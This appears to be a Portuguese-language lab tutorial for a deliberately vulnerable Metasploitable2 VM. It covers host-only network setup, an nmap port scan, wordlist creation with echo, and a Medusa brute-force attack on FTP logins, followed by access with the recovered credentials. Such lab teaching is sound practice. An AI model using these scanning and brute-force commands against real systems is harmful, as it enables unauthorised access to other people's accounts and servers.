Primeiro precisaremos incluir as duas maquinas na mesma rede (Linux e metaploistable2). No menu "configurações" > Rede > "ligado a" iremos escolher a opção "host only" em ambas as maquinas. 

<img width="888" height="226" alt="image" src="https://github.com/user-attachments/assets/df813600-70db-496f-8ce3-c73cd5717a19" />

* Para identificar o ip da maquina irá utilizar o script "ip a" 
* O ip que deseja localizar irá visualuzar no campo "inet" 
* Para certificarse que as maquinas estão na mesma rede utilize o script " ping -C 3 IP" 

<img width="555" height="183" alt="image" src="https://github.com/user-attachments/assets/55309710-1d00-46f1-9f46-c67d3218ee45" />

**Simulação FTP **

Para enumerar as portas abertas iremos utilizar o Nmap = nmap -sV -p 21,22,80,445,139,IP

<img width="612" height="446" alt="image" src="https://github.com/user-attachments/assets/62a5cefe-f0a8-45db-9241-8b8dcbee2cbd" />

Para conectar ao ftp aberto ira utilizar = ftp Ip 

<img width="392" height="89" alt="image" src="https://github.com/user-attachments/assets/79d5f495-1cbe-4409-a4db-293d36a52261" />

**Ataque de força bruta utilizando Medusa**

Para criar listas com opções de usuarios utilize = echo -e "user\nmsfadmin\nadmin\nroot" > user. txt 
(será criado um arquivo txt com os usuarios user\nmsfadmin\nadmin\nroot) 

Para criar listas com opções de senhas utilize = echo -e "123456\npassword\nqwerty\nmsfadmin" > pass. txt
(será criado um arquivo txt com as senhas "123456\npassword\nqwerty\nmsfadmin") 

Após criar as listas com possiveis usuarios e senhas irá iniciar o ataque utilizando o medusa: 

medusa -h 192.168.56.104 -U user.txt -P pass.txt -M ftp -t 6

Se uma das combinações darem certo, irá retornar "sucess" no usuario e senha corrretos 

<img width="630" height="45" alt="image" src="https://github.com/user-attachments/assets/ff521918-05d6-4a0a-926e-007056d05522" />

Ao tentar conectar novamente no ftp com o script "ftp Ip" e incluir as senhas que descobriu, conseguirá acessar com sucesso:

<img width="513" height="233" alt="image" src="https://github.com/user-attachments/assets/de5f65ec-2793-4fd8-8319-1c650fa1d227" />






